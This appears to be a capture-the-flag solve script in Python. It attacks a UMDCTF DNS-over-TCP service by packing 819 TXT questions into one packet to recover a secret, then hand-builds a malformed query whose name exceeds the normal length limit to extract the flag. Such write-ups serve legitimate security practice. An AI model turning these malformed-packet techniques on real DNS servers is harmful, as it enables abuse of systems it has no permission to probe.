#!/usr/bin/env python3
from pwn import remote
from dnslib import DNSRecord, DNSQuestion, QTYPE, DNSHeader

HOST, PORT = "challs.umdctf.io", 32323

io = remote(HOST, PORT)

# Query 1: ask for all 819 indices in one DNS packet
q = DNSRecord(DNSHeader(id=0x1234, rd=0))
for i in range(819):
    q.add_question(DNSQuestion(f"{i}.inside.info", QTYPE.TXT))

pkt = q.pack()
print(f"[*] Q1 packet size: {len(pkt)}")
io.send(len(pkt).to_bytes(2, "big") + pkt)

resp_len = int.from_bytes(io.recv(2), "big")
resp = io.recv(resp_len)
while len(resp) < resp_len:
    resp += io.recv(resp_len - len(resp))

r = DNSRecord.parse(resp)
print(f"[*] Got {len(r.rr)} answers")

secret = [None] * 819
for rr in r.rr:
    name = str(rr.rname)
    idx = int(name.split('.')[0])
    char = str(rr.rdata).strip('"')
    secret[idx] = char

assert all(c is not None for c in secret), "Missing chars!"
secret_str = ''.join(secret)
print(f"[*] Secret: {secret_str[:80]}...")

# Build the magic subdomain: chunks of 63 joined by '.'
k = 819
subdomain = '.'.join([secret_str[i:i+63] for i in range(0, k - 63 + 1, 63)])
target = subdomain + ".inside.info"
print(f"[*] Target len: {len(target)}")

# Query 2: build raw DNS packet with the long qname (bypasses dnslib's 253 cap)
import struct
header = struct.pack("!HHHHHH", 0x4321, 0x0000, 1, 0, 0, 0)  # id, flags, qd, an, ns, ar
qname_wire = b""
for label in target.split("."):
    if label:
        qname_wire += bytes([len(label)]) + label.encode()
qname_wire += b"\x00"
question = qname_wire + struct.pack("!HH", QTYPE.TXT, 1)  # qtype=TXT, qclass=IN
pkt2 = header + question
print(f"[*] Q2 packet size: {len(pkt2)}")
io.send(len(pkt2).to_bytes(2, "big") + pkt2)

resp_len = int.from_bytes(io.recv(2), "big")
resp = b""
while len(resp) < resp_len:
    resp += io.recv(resp_len - len(resp))

r2 = DNSRecord.parse(resp)
for rr in r2.rr:
    print(f"[+] {rr.rname} {rr.rdata}")

io.close()
